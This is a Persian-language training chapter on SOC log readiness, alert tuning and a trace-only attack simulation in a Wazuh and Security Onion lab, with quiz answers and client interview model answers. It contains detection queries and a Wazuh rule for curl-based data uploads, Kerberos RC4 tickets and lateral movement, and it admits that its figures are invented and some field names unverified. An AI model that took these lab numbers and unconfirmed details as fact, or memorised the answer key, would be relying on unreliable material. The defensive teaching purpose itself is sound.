**بینش 5 : جای خالی در timeline**

- موقعیت : معلوم نیست credential حساب hd.ops چطور به دست مهاجم رسیده است.
- ‏junior : محتمل‌ترین داستان را به‌عنوان واقعیت می‌نویسد.
- ‏senior : می‌نویسد «نامعلوم»، می‌گوید کدام داده جوابش را می‌داد و چرا آن داده نیست.
- درس : یک حدسِ نوشته‌شده به‌جای واقعیت، اعتبار کل گزارش را می‌برد.

**بینش 6 : مرحله‌ی بدون alert**

- موقعیت : آخرین alert برای ساخت سرویس روی WS01 است و بعد سکوت.
- ‏junior : ‏timeline را همان‌جا می‌بندد.
- ‏senior : می‌پرسد «مهاجم بعد از رسیدن به اینجا چه می‌خواست؟» و session را تا آخر دنبال می‌کند.
- درس : ‏alert شروع تحقیق است، نه مرز آن.

**بینش 7 : بستن engagement**

- موقعیت : گزارش تحویل شده و همه راضی‌اند.
- ‏junior : کار را تمام‌شده می‌داند.
- ‏senior : حساب‌ها را می‌بندد، بسته‌شدنشان را تأیید می‌کند و تاریخ نابودی داده را امضا می‌گیرد.
- درس : ‏engagement وقتی تمام می‌شود که هیچ ردی از تو در محیط مشتری نمانده باشد.

---

## 7. خلاصه‌ی دستورها و queryها

| دستور یا query | ابزار | هدف | مثال آماده‌ی اجرا |
|---|---|---|---|
| `PRO-02-Get-HostLogReadiness.ps1` | ‏PowerShell روی host | لایه‌ی 1 آمادگی لاگ | `.\PRO-02-Get-HostLogReadiness.ps1 -Role Workstation -OutFile C:\ProgramData\PRO-02\readiness-WS01.csv` |
| `PRO-02-log-readiness-check.py` | ‏Python روی SRV-LNX01 | لایه‌ی 3، ماتریس | `python3 PRO-02-log-readiness-check.py --matrix PRO-02-readiness-matrix-lab.csv --index 'wazuh-archives-*' --window-days 21 --insecure` |
| `PRO-02-alert-noise-report.py` | ‏Python روی SRV-LNX01 | ‏noise قبل و بعد | `python3 PRO-02-alert-noise-report.py --from 2028-01-19T08:00:00Z --to 2028-01-25T00:00:00Z --compare-from 2028-01-26T08:00:00Z --compare-to 2028-02-01T00:00:00Z --insecure` |
| `_count` | ‏curl و indexer | تست دسترسی و شمارش سریع | `curl -sk -u pro02_ro "https://10.10.10.50:9200/wazuh-archives-*/_count?q=agent.name:DC01"` |
| صف Tier 1 | Wazuh Discover | همان صف L3-02 | `rule.level:>=7 AND NOT rule.groups:l302_suppressed` |
| ‏suppressionهای این فصل | Wazuh Discover | ممیزی آنچه ساکت شده | `rule.groups:pro02_tuned` |
| ‏marker | Wazuh Discover، ‏archives | یافتن فعالیت برچسب‌دار | `"PRO02-SIM-CORP-2028-01"` |
| ‏RC4 ticket | Wazuh Discover، ‏archives | ‏CA-H05 | `agent.name:DC01 AND data.win.system.eventID:4769 AND data.win.eventdata.ticketEncryptionType:0x17 AND NOT data.win.eventdata.serviceName:*$` |
| ‏logon شبکه‌ای | Wazuh Discover | ‏lateral movement به WS01 | `agent.name:WS01 AND data.win.system.eventID:4624 AND data.win.eventdata.logonType:3 AND data.win.eventdata.ipAddress:10.10.10.22` |
| سرویس تازه | Wazuh Discover | ‏S4 | `agent.name:WS01 AND data.win.system.eventID:(7045 OR 4697)` |
| ‏upload با curl | Wazuh Discover | ‏S6 و rule ‏109220 | `data.win.eventdata.originalFileName:curl.exe AND data.win.eventdata.commandLine:(*data-binary* OR *upload-file*)` |
| ‏conn.log | Security Onion Hunt | شاهد شبکه‌ی S6 | `event.dataset:conn AND source.ip:10.10.10.21 AND destination.ip:10.10.99.5` |
| `wazuh-logtest` | wazuh manager | تست rule قبل از deploy | `/var/ossec/bin/wazuh-logtest` و بعد paste نمونه |
| `L3-02-run-tests.py` | wazuh manager | تست‌های regression | `python3 L3-02-run-tests.py logtest` |
| `PRO-02-Invoke-IncidentSimulation.ps1` | ‏PowerShell روی WS01 و WS02 | شبیه‌سازی trace-only | `.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S1 -AuthorizationId AUTH-2028-01-A1` |
| پاک‌سازی | PowerShell | برگرداندن host | `.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage Cleanup -AuthorizationId AUTH-2028-01-A1` |
| `verify-agent-conf` | wazuh manager | بررسی agent.conf قبل از پخش | `/var/ossec/bin/verify-agent-conf` |

- نام فیلدهای Security Onion ‏(`event.dataset`، ‏`source.ip`) به نسخه‌ی 2.4 بستگی دارد. در 3.x دوباره بررسی کن.

---

## 8. آزمون

**چندگزینه‌ای**

1. در ماتریس آمادگی، ‏DC01/kerberos-4769 در archives ‏OK و در alerts ‏MISSING است. درست‌ترین نتیجه کدام است؟
   - الف) ‏audit policy روی DC01 خاموش است.
   - ب) ‏agent ‏4769 را نمی‌فرستد.
   - ج) لاگ می‌رسد ولی هیچ rule با level ≥ 3 رویش نمی‌نشیند.
   - د) ‏index ‏alerts خراب است.

2. کدام suppression قابل‌قبول است؟
   - الف) ‏`agent.name:WS01` برای rule ‏101705.
   - ب) کاربر SYSTEM برای rule ‏101705.
   - ج) ‏parent دقیق، کاربر و شکل command line با هم، در level 3.
   - د) بردن rule ‏101705 به level 0.

3. چرا پنجره‌ی «بعد» در 2028-02-01T00:00Z تمام می‌شود؟
   - الف) چون archives فقط 21 روز است.
   - ب) چون شبیه‌سازی همان روز اجرا می‌شود و عددها را آلوده می‌کند.
   - ج) چون مجوز آن روز تمام می‌شود.
   - د) دلیل خاصی ندارد.

4. ‏state برابر STALE در ماتریس یعنی چه؟
   - الف) در کل پنجره داده‌ای نبوده.
   - ب) داده بوده ولی آخرین رویداد از آستانه قدیمی‌تر است.
   - ج) ‏query خطا داده.
   - د) ردیف required نیست.

5. چرا marker مرحله‌ی S1 را rule ‏109200 ندید؟
   - الف) ‏rule خراب بود.
   - ب) ‏marker داخل base64 بود و در command line خوانا نبود.
   - ج) ‏Sysmon روی WS02 خاموش بود.
   - د) ‏level آن 3 است.

6. مشاور در فاز P3 شاهد مهاجم واقعی می‌بیند. اولین کار درست کدام است؟
   - الف) پاک‌کردن persistence.
   - ب) ادامه‌ی hunt تا تصویر کامل شود.
   - ج) توقف، حفظ وضعیت و تماس طبق بند کشف نفوذ فعال.
   - د) نوشتن در گزارش نهایی.

**پاسخ کوتاه**

7. سه لایه‌ی آمادگی لاگ را نام ببر و برای هرکدام یک ابزار بررسی از این فصل بگو.

8. جدول شروع telemetry چه سؤالی را جواب می‌دهد و چرا WS01 و WS02 تاریخ 2027-09-18 دارند؟

9. چرا rule ‏109213 هم نام سرویس و هم مسیر فایل را شرط می‌گذارد؟

10. دو دلیل بگو که چرا confidence نتیجه‌ی فاز P3 «محتمل» است نه «تأییدشده».

11. چرا SID ‏1130054 برای مرحله‌ی S6 ‏alert نداد و چرا این خرابی نیست؟

**نوشتن query یا rule**

12. یک query برای Discover بنویس که همه‌ی alertهای suppressشده‌ی این فصل را در یک هفته نشان بدهد و بگو چرا باید هر ماه نگاهش کنی.

13. یک query بنویس که روی WS01 همه‌ی processهای session با `logonId` برابر `0x5d01b34` را بدهد.

14. اسکلت یک child rule برای Wazuh بنویس که rule ‏109220 را وقتی مقصد یک IP خام است به level 12 ببرد. (فقط ساختار و regex)

**خواندن لاگ**

15. در این رویداد سه نشانه‌ی lateral movement را پیدا کن:

```json
{"data":{"win":{"system":{"eventID":"4624","computer":"WS01.corp.internal"},
 "eventdata":{"targetUserName":"hd.ops","logonType":"3","ipAddress":"10.10.10.22",
  "authenticationPackageName":"Kerberos","elevatedToken":"%%1842"}}}}
```

16. این خط conn.log چه می‌گوید و چه چیزی را نمی‌گوید؟

```json
{"id.orig_h":"10.10.10.21","id.resp_h":"10.10.99.5","id.resp_p":443,"service":"ssl",
 "orig_bytes":414310,"resp_bytes":2961,"conn_state":"SF"}
```

17. این 4697 را 109213 می‌گیرد یا 101724؟ چرا؟

```json
{"eventdata":{"serviceName":"MpKsl7F00AB12","serviceFileName":"C:\\Users\\Public\\MpKslDrv.sys","serviceType":"0x1"}}
```

**سناریو**

18. مشتری بعد از دیدن کاهش 91.5٪ می‌گوید «همین کار را برای 103134 هم بکن، هنوز 38 تا می‌آید». چه می‌کنی و چه می‌گویی؟

19. روز دوم فاز P1 می‌فهمی syslog میکروتیک سه روز قطع بوده و کسی نمی‌داند چه کسی logging را غیرفعال کرده است. قدم‌های بعدی‌ات چیست و در گزارش چه می‌نویسی؟

**سبک مصاحبه (از بینش‌ها)**

20. (بینش 1) مدیرعامل می‌پرسد: «پس خیالم راحت باشد که کسی داخل شبکه نیست؟» در سه جمله جواب بده.

پاسخ‌ها در «پاسخ‌نامه‌ی آزمون» در انتهای فصل است.
سؤال‌های 18 (بینش 3)، 19 (بینش 5) و 20 (بینش 1) از بخش 6 آمده‌اند.

---

## 9. سؤال‌های مصاحبه

در فصل‌های PRO مصاحبه‌گر یک مشتری بالقوه است، نه مدیر فنی.

1. ‏[L2] از کجا بدانم چیزی از چشم شما نیفتاده است؟
2. ‏[L3] اگر وسط کار مهاجم فعال پیدا کنید چه می‌شود؟
3. ‏[L2] چرا Domain Admin نمی‌خواهید؟ پیمانکار قبلی می‌گرفت و کار سریع‌تر بود.
4. ‏[L2] گفتید alertها 91٪ کم شد. از کجا بدانم فقط چشممان را نبسته‌اید؟
5. ‏[L1] آمادگی لاگ یعنی چه و چرا باید برایش پول بدهم؟ ما که SIEM داریم.
6. ‏[L3] شبیه‌سازی حمله روی شبکه‌ی من خطر ندارد؟
7. ‏[L2] در آخر کار یک گواهی می‌دهید که شبکه‌ی ما امن است؟
8. ‏[L3] دو مرحله از شش مرحله‌ی حمله را SOC ما ندید. یعنی SOC ما بد است؟
9. ‏[L2] با داده‌های ما بعد از پروژه چه می‌کنید؟
10. ‏[L1] گزارش شما چند صفحه است و من کدامش را باید بخوانم؟
11. ‏[L3] اگر در گزارش چیزی را «نامعلوم» بنویسید، من برای چه پول داده‌ام؟
12. ‏[L2] بعد از رفتن شما چه چیزی عوض شده که خودمان بتوانیم نگهش داریم؟

سؤال‌های 4 و 7 و 11 آن‌هایی هستند که جواب بدیهی‌شان غلط است.
پاسخ‌ها در «پاسخ‌نامه‌ی مصاحبه» در انتهای فصل است.

---

## 10. افزوده‌ها

### 10.1 نسخه‌ها و تفاوت‌ها (بررسی‌شده در 2026-12-15)

- ‏Wazuh : نسخه‌ی مبنا 4.14.11 است و طبق release notes در 25 نوامبر 2026 منتشر شده. ‏GA نسخه‌ی 5.0 تأیید نشد. مستندات beta می‌گوید ارتقای in-place از 4.x ندارد. پس ruleها و queryهای این فصل را روی 5.x دوباره تست کن.
- ‏Security Onion : شاخه‌ی 2.4 در 1 اکتبر 2026 به پایان عمر رسیده است. شاخه‌ی 3.x فقط روی Oracle Linux 9 است. لابراتوار هنوز 2.4.211 است. در پروژه‌ی واقعی این خودش یک یافته است.
- ‏ATT&CK : نسخه‌ی v20.1 ‏(5 نوامبر 2026). صفحه‌ی تاریخچه‌ی نسخه‌ها در روز بررسی ناهم‌خوان بود. شناسه‌های این فصل همه از تکنیک‌های قدیمی و پایدارند.
- ‏Windows : ‏event ‏4769 فقط روی DC تولید می‌شود. بعد از به‌روزرسانی ژانویه‌ی 2025 فیلدهای تازه دارد. نام دقیق فیلدها را در لابراتوار خودت ببین.

### 10.2 افزوده‌های این فصل

- **افزوده :** فاز P0 ‏(kickoff) در متن درخواست فقط نام برده شده بود. تست 403 برای دسترسی فقط‌خواندنی اضافه شد.
- **افزوده :** دفتر suppression با تاریخ انقضا (T-3). از suppressionهای منقضیِ واقعیِ فصل‌های L1-05، ‏L1-06، ‏L1-08 و L3-02 ساخته شد.
- **افزوده :** کنترل جبرانی FIM ‏(rule ‏109211) برای suppression روی Velociraptor.
- **افزوده :** برگه‌ی امتیاز در برابر ground truth و تفکیک «پوشش alert» از «پوشش تحقیق».
- **افزوده :** ترفند tripwire در بستن engagement با list فصل L2-01.
- **افزوده :** یافته‌ی F-H1 ‏(حساب `acceptance` جامانده از PRO-01) تا درس بستن دسترسی از خود کتاب دربیاید.

آنچه این فصل به فصل‌های قبل اضافه می‌کند: فقط ruleهای 109200 تا 109221، یک بلوک agent.conf و سه اسکریپت. بقیه استفاده‌ی دوباره است.

### 10.3 منابع بررسی‌شده

- ‏documentation.wazuh.com : ‏release notes شاخه‌ی 4.14، صفحه‌ی rules syntax ‏(رفتار overwrite، ‏`no_full_log`، ‏`if_sid`).
- بحث‌های انجمن Wazuh درباره‌ی rule ‏60103 و eventهای موفق Security. این منبع رسمی نیست.
- ‏learn.microsoft.com : صفحه‌ی event ‏4769.
- ‏attack.mitre.org : صفحه‌ی نسخه‌ها و به‌روزرسانی‌ها.
- وبلاگ و مستندات Security Onion : پایان عمر 2.4 و انتشار 3.x.
- هیچ داده‌ی مشتری، نام host واقعی یا IP واقعی در جست‌وجوها نبود. هیچ کد exploit یا ابزار تهاجمی جست‌وجو نشد.

### 10.4 جزئیات نامطمئن

- هیچ اسکریپت یا rule این فصل اجرا نشده است. حتی selftest اسکریپت‌های Python فقط با چشم مرور شد.
- شکل command line ‏PowerShell در Velociraptor ‏(`-ExecutionPolicy Unrestricted -encodedCommand`) از حافظه است و تأیید نشده.
- ترتیب ارزیابی ruleهای هم‌سطح (sibling) در Wazuh : فرض این است که level بالاتر اول امتحان می‌شود. تأیید نشده. توضیح در فایل rule هست.
- اینکه 4769 در alerts نمی‌آید به ruleset بستگی دارد و در بعضی نصب‌ها rule ‏60106 رویش می‌نشیند.
- نام فیلدهای decode‌شده‌ی 4697 و 7045 ‏(`serviceFileName`، ‏`imagePath`) از ruleهای L1-07 برداشته شده، نه از تست تازه.
- پیشوند `\??\` در مسیر driver و مقدار `%%1842` برای `elevatedToken` از حافظه است.
- ‏FIM به شکل realtime روی `C:\Program Files\Velociraptor` و نام فیلد `file` در rule ‏109211 تست نشده است.
- پارامترهای `L2-05-lab-sink.py` و باز بودن مسیر LAN به 10.10.99.5 فرض است.
- نام فیلدهای Security Onion در جدول بخش 7 بررسی نشده است.
- همه‌ی عددها (3,059، 259، 38,114 و بقیه) ساختگی‌اند. فقط سازگاری درونی‌شان بررسی شده است.
- رفتار دقیق `sc.exe start` برای سرویسی که binPath آن `cmd.exe /c echo` است (خطای 1053 و eventهای 7009 و 7000) از تجربه‌ی عمومی است، نه از تست این فصل.

---

## پاسخ‌نامه‌ی آزمون

1. ج. ‏archives همه‌چیز را دارد. ‏alerts فقط eventهای دارای rule با level ≥ 3 را دارد.
2. ج. بقیه یا پهن‌اند یا رد را کامل پاک می‌کنند.
3. ب.
4. ب.
5. ب.
6. ج.
7. لایه‌ی host با `PRO-02-Get-HostLogReadiness.ps1`. لایه‌ی agent با وضعیت سرویس و canaryهای L1-03. لایه‌ی index با `PRO-02-log-readiness-check.py`.
8. می‌گوید هر host از چه تاریخی داده‌ی قابل‌اتکا دارد. آن دو در 2027-09-18 ‏rebuild شدند و agent تازه (013 و 014) گرفتند.
9. چون نام را مهاجم آزادانه انتخاب می‌کند. مسیر زیر `Definition Updates` را فقط SYSTEM و TrustedInstaller می‌توانند بنویسند.
10. دو تا از این‌ها: ‏archives فقط 21 روز، ‏EX01 با پوشش محدود، بدون تحلیل memory، بدون بررسی mailbox، قطعی لاگ روتر.
11. چون آن rule فقط upload بالای 4 MB از 10.10.10.30 را می‌بیند. ‏S6 حدود 0.4 MB از 10.10.10.21 بود. ‏rule طبق طراحی کار کرد. ‏gap در پوشش است، نه در rule.
12. ‏`rule.groups:pro02_tuned` (یا `rule.groups:l302_suppressed` برای همه). چون suppression جایی است که مهاجم پنهان می‌شود. باید ببینی حجم یا شکلش عوض شده یا نه.
13. ‏`agent.name:WS01 AND data.win.system.eventID:1 AND data.win.eventdata.logonId:0x5d01b34`.
14. اسکلت:

```xml
<rule id="109221" level="12">
  <if_sid>109220</if_sid>
  <field name="win.eventdata.commandLine" type="pcre2">(?i)https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(?::\d{1,5})?(?:/|\s|"|$)</field>
  <description>curl.exe file upload to a literal IP</description>
</rule>
```

15. ‏`logonType 3` (شبکه‌ای)، ‏`ipAddress 10.10.10.22` (از یک workstation دیگر، نه از سرور مدیریت)، ‏`elevatedToken %%1842` (با حق admin).
16. می‌گوید WS01 حدود 414 KB به 10.10.99.5 روی 443 فرستاده و 3 KB گرفته و اتصال عادی بسته شده. محتوا، نام فایل و process فرستنده را نمی‌گوید. آن‌ها از Sysmon می‌آیند.
17. ‏101724. نام می‌خواند ولی مسیر زیر `Definition Updates` نیست. تازه `serviceType 0x1` در `C:\Users\Public` یعنی kernel driver از پوشه‌ی کاربر. این را باید فوری escalate کنی.
18. انجام نمی‌دهم. ‏38 مورد در 136 ساعت حدود 7 در روز است و قابل‌کار است. آن rule یکی از چهار ruleی بود که شبیه‌سازی را گرفت. به مشتری می‌گویم هدف tuning صف قابل‌کار است، نه صف خالی. اگر یک منبع مشخص تکراری بود، برای همان یک child rule باریک با تست منفی می‌نویسم.
19. اول فعال‌کردن دوباره با h.ahmadi و ثبت زمان دقیق. بعد جست‌وجوی شاهد: لاگ محلی روتر، ‏logon به روتر در بقیه‌ی منابع، ‏change requestها. اگر جواب نبود، در گزارش می‌نویسم «نامعلوم»، بازه‌ی کور را با دقیقه می‌نویسم و توصیه‌ی هشدار «منبع ساکت» می‌دهم. حدس نمی‌زنم که کار upgrade بوده است.
20. «در پنج نوع رفتاری که بررسی کردیم، روی این پنج سیستم و در سه هفته‌ی گذشته، نشانه‌ای از حضور مهاجم ندیدیم. دو جا دید ما محدود بود: سرور ایمیل و هر چیزی قدیمی‌تر از سه هفته. برای اینکه دفعه‌ی بعد این جواب محکم‌تر باشد، سه توصیه‌ی اول گزارش را انجام بدهید.»

---

## پاسخ‌نامه‌ی مصاحبه

### پاسخ 1 ‏[L2] : از کجا بدانم چیزی از چشم شما نیفتاده است؟

- پاسخ نمونه : «نمی‌توانم قول بدهم چیزی نیفتاده. می‌توانم دقیق بگویم کجا را نگاه کردم و کجا را نتوانستم. برای هر جست‌وجو یک آزمون دارم که نشان می‌دهد اگر آن رفتار بود، می‌دیدمش. جاهای کور را هم جدا فهرست می‌کنم.»
- نگرانی واقعی مشتری : پول بدهد و بعد غافلگیر شود.
- پاسخ ضعیف : «ابزارهای ما همه‌چیز را می‌بینند.»
- سؤال بعدی : «آن آزمون یعنی چه؟» پاسخ کوتاه: یک نمونه‌ی بی‌خطر از همان رفتار را در محیط می‌سازیم و می‌بینیم جست‌وجو پیدایش می‌کند یا نه.

### پاسخ 2 ‏[L3] : اگر وسط کار مهاجم فعال پیدا کنید چه می‌شود؟

- پاسخ نمونه : «این در قرارداد یک بند جدا دارد. کار جاری می‌ایستد. ظرف 30 دقیقه به فرد مشخص‌شده زنگ می‌زنم. چیزی را پاک نمی‌کنم چون شاهد از بین می‌رود و مهاجم خبردار می‌شود. تصمیم مهار با شماست. ادامه‌ی کار به‌عنوان incident response یک تغییر scope با امضای شماست.»
- نگرانی واقعی مشتری : مشاور سرخود کاری بکند که کسب‌وکار بخوابد، یا پنهان کند.
- پاسخ ضعیف : «فوراً دستگاه را قطع و پاک‌سازی می‌کنیم.»
- سؤال بعدی : «اگر آن فرد جواب نداد؟» پاسخ کوتاه: نفر دوم و سومِ همان فهرست تماس که در kickoff تست شده است.

### پاسخ 3 ‏[L2] : چرا Domain Admin نمی‌خواهید؟

- پاسخ نمونه : «برای این کار خواندن لاگ کافی است. اگر چیزی پیدا شود، نباید حساب من یکی از حساب‌هایی باشد که باید بررسی شود. تغییرها را همکار شما اجرا می‌کند و من کنارش هستم. کمی کندتر است ولی یافته‌ها قابل‌دفاع می‌مانند.»
- نگرانی واقعی مشتری : کندی و درگیرشدن وقت تیم خودش.
- پاسخ ضعیف : «هر طور راحتید، با admin هم کار می‌کنیم.»
- سؤال بعدی : «چقدر از وقت تیم من را می‌گیرد؟» پاسخ کوتاه: عدد مشخص از SOW. در این پروژه حدود دو ساعت در روز از یک نفر در فازهای P1 و P2.

### پاسخ 4 ‏[L2] : از کجا بدانم فقط چشممان را نبسته‌اید؟ (جواب بدیهی غلط است)

- جواب بدیهی و غلط : «چون ruleها را حذف نکردیم، فقط کم‌اهمیت کردیم.»
- پاسخ نمونه : «سه دلیل دارم. اول، هیچ هشداری حذف نشد. موردهای کنارگذاشته هنوز ثبت می‌شوند و هر ماه قابل‌مرورند. دوم، هر مورد یک آزمون منفی دارد: همان رفتار از یک مسیر غیرمجاز هنوز هشدار می‌دهد. سوم و مهم‌تر، بعد از این تغییر یک حمله‌ی شبیه‌سازی‌شده اجرا کردیم و همان دو هشدار پرتکرار هنوز آن را گرفتند.»
- نگرانی واقعی مشتری : عدد قشنگ به قیمت کورشدن.
- پاسخ ضعیف : «91٪ کاهش خودش نشان می‌دهد کار درست بوده.»
- سؤال بعدی : «شش ماه بعد چه؟» پاسخ کوتاه: هر مورد تاریخ بازبینی و صاحب دارد. در این پروژه 2028-07-26.

### پاسخ 5 ‏[L1] : آمادگی لاگ یعنی چه؟

- پاسخ نمونه : «SIEM فقط چیزی را نشان می‌دهد که به آن برسد. من بررسی می‌کنم برای هر سؤال مهم، مثل "چه کسی وارد سرور ایمیل شد"، داده واقعاً ثبت می‌شود، می‌رسد و چند روز می‌ماند. در همین لابراتوار لاگ روتر سه روز قطع بود و کسی نمی‌دانست.»
- نگرانی واقعی مشتری : پول دوباره برای چیزی که فکر می‌کند دارد.
- پاسخ ضعیف : توضیح audit policy و event ID برای مدیر.
- سؤال بعدی : «خروجی‌اش چیست؟» پاسخ کوتاه: یک جدول سبز و قرمز و فهرست اصلاح با صاحب و تاریخ.

### پاسخ 6 ‏[L3] : شبیه‌سازی حمله خطر ندارد؟

- پاسخ نمونه : «این شبیه‌سازی فقط رد حمله را می‌سازد، نه خود حمله را. از دستورهای خود ویندوز استفاده می‌کند. بدافزار، ‏exploit و سرقت رمز ندارد. فقط روی سیستم‌های نام‌برده، در ساعت توافق‌شده و با مجوز کتبی جدا اجرا می‌شود. هر قدم برچسب دارد و آخرش پاک‌سازی و تأیید می‌شود. ریسک باقی‌مانده این است که تیم شما چند هشدار واقعی‌نما ببیند، که هدف همین است.»
- نگرانی واقعی مشتری : خرابی سرویس و مسئولیت حقوقی.
- پاسخ ضعیف : «هیچ خطری ندارد.»
- سؤال بعدی : «روی سرور ایمیل هم اجرا می‌کنید؟» پاسخ کوتاه: فقط اگر در مجوز نام برده شده باشد. در این پروژه نبود.

### پاسخ 7 ‏[L2] : گواهی می‌دهید که شبکه‌ی ما امن است؟ (جواب بدیهی غلط است)

- جواب بدیهی و غلط : «بله، اگر چیزی پیدا نشود.»
- پاسخ نمونه : «نه، و هر کس چنین گواهی‌ای بدهد باید به او شک کنید. چیزی که می‌دهم دقیق‌تر و قابل‌دفاع‌تر است: در این سیستم‌ها، این بازه و این رفتارها، شاهدی از نفوذ ندیدیم و اینجاها دید نداشتیم. این جمله را می‌توانید به هیئت‌مدیره یا ممیز نشان بدهید.»
- نگرانی واقعی مشتری : یک کاغذ برای مدیر بالادست یا ممیز.
- پاسخ ضعیف : «بله» یا یک «نه» خشک بدون جایگزین.
- سؤال بعدی : «پس برای ممیز چه بدهم؟» پاسخ کوتاه: ‏executive summary همین گزارش به‌علاوه‌ی فهرست توصیه‌ها با وضعیت اجرا.

### پاسخ 8 ‏[L3] : دو مرحله را SOC ما ندید. یعنی SOC ما بد است؟

- پاسخ نمونه : «نه. چهار مرحله در چند ثانیه هشدار داد، که خوب است. دو مرحله‌ی آخر هشدار نداشت ولی داده‌اش ثبت شده بود و در تحقیق پیدا شد. یعنی مشکل دید نبود، مشکل نبودِ یک قاعده بود. یکی را همان هفته اضافه کردیم و دوباره آزمودیم. دومی را عمداً قاعده نکردیم چون هشدار کاذب زیادی می‌ساخت.»
- نگرانی واقعی مشتری : آیا روی آدم‌ها و ابزار غلط سرمایه گذاشته است.
- پاسخ ضعیف : مقصر دانستن تیم مشتری، یا کوچک‌کردن gap.
- سؤال بعدی : «اگر مهاجم واقعی بود چقدر داده می‌برد؟» پاسخ کوتاه: شبیه‌سازی این را اندازه نمی‌گیرد. می‌گوید از اولین هشدار تا خروج داده 39 دقیقه فاصله بود. آیا تیم در 39 دقیقه مهار می‌کند، سؤال تمرین بعدی است.

### پاسخ 9 ‏[L2] : با داده‌های ما چه می‌کنید؟

- پاسخ نمونه : «تحلیل روی سیستم خود شما انجام شد و لاگ خام بیرون نرفت. چیزی که پیش من است گزارش و یادداشت‌هاست. 30 روز بعد از پذیرش نهایی نابود می‌شود و گواهی نابودی می‌دهم. تاریخش در این پروژه 2028-03-09 است.»
- نگرانی واقعی مشتری : نشت داده از طرف پیمانکار.
- پاسخ ضعیف : «نگران نباشید، محرمانه است.»
- سؤال بعدی : «حساب‌هایی که ساختیم؟» پاسخ کوتاه: روز آخر بسته و تأیید می‌شوند و استفاده‌ی دوباره‌شان هشدار می‌دهد.

### پاسخ 10 ‏[L1] : کدام بخش گزارش را بخوانم؟

- پاسخ نمونه : «صفحه‌ی اول برای شماست: چه دیدیم، یعنی چه، و سه تصمیمی که از شما می‌خواهیم. بقیه برای تیم فنی است تا بتواند هر ادعا را خودش بررسی کند.»
- نگرانی واقعی مشتری : وقت.
- پاسخ ضعیف : «همه‌اش مهم است.»
- سؤال بعدی : «آن سه تصمیم چقدر هزینه دارد؟» پاسخ کوتاه: برای هر کدام تخمین زمان نفر در گزارش هست. قیمت‌گذاری کار اجرا جداست.

### پاسخ 11 ‏[L3] : اگر «نامعلوم» بنویسید برای چه پول داده‌ام؟ (جواب بدیهی غلط است)

- جواب بدیهی و غلط : قول‌دادن که همه‌چیز معلوم خواهد شد، یا پرکردن جای خالی با محتمل‌ترین حدس.
- پاسخ نمونه : «برای اینکه بدانید کدام حرف من شاهد دارد و کدام ندارد. اگر جای خالی را با حدس پر کنم و شما بر اساس آن تصمیم بگیرید، ضررش با شماست. کنار هر "نامعلوم" هم می‌نویسم کدام داده جوابش را می‌داد و چطور از این به بعد آن داده را داشته باشید.»
- نگرانی واقعی مشتری : کار نصفه تحویل بگیرد.
- پاسخ ضعیف : «گاهی پیش می‌آید.»
- سؤال بعدی : «در این پروژه چه چیزی نامعلوم ماند؟» پاسخ کوتاه: دو چیز. چه کسی لاگ روتر را قطع کرد، و در سناریوی شبیه‌سازی رمز حساب مشترک چطور به دست آمد.

### پاسخ 12 ‏[L2] : بعد از رفتن شما چه چیزی می‌ماند؟

- پاسخ نمونه : «چهار چیز که بدون من کار می‌کند: جدولی که هر هفته می‌گوید کدام لاگ قطع شده، دفتر استثناها با تاریخ بازبینی، قاعده‌های تازه که در همان مخزن و آزمون خودکار شما هستند، و یک سناریوی حمله که هر فصل می‌توانید دوباره اجرا کنید.»
- نگرانی واقعی مشتری : وابستگی دائمی به مشاور.
- پاسخ ضعیف : پیشنهاد قرارداد پشتیبانی به‌عنوان جواب.
- سؤال بعدی : «چه کسی در تیم من صاحب این‌هاست؟» پاسخ کوتاه: نام مشخص در گزارش. در این پروژه b.tehrani برای قاعده‌ها و h.ahmadi برای منابع لاگ.
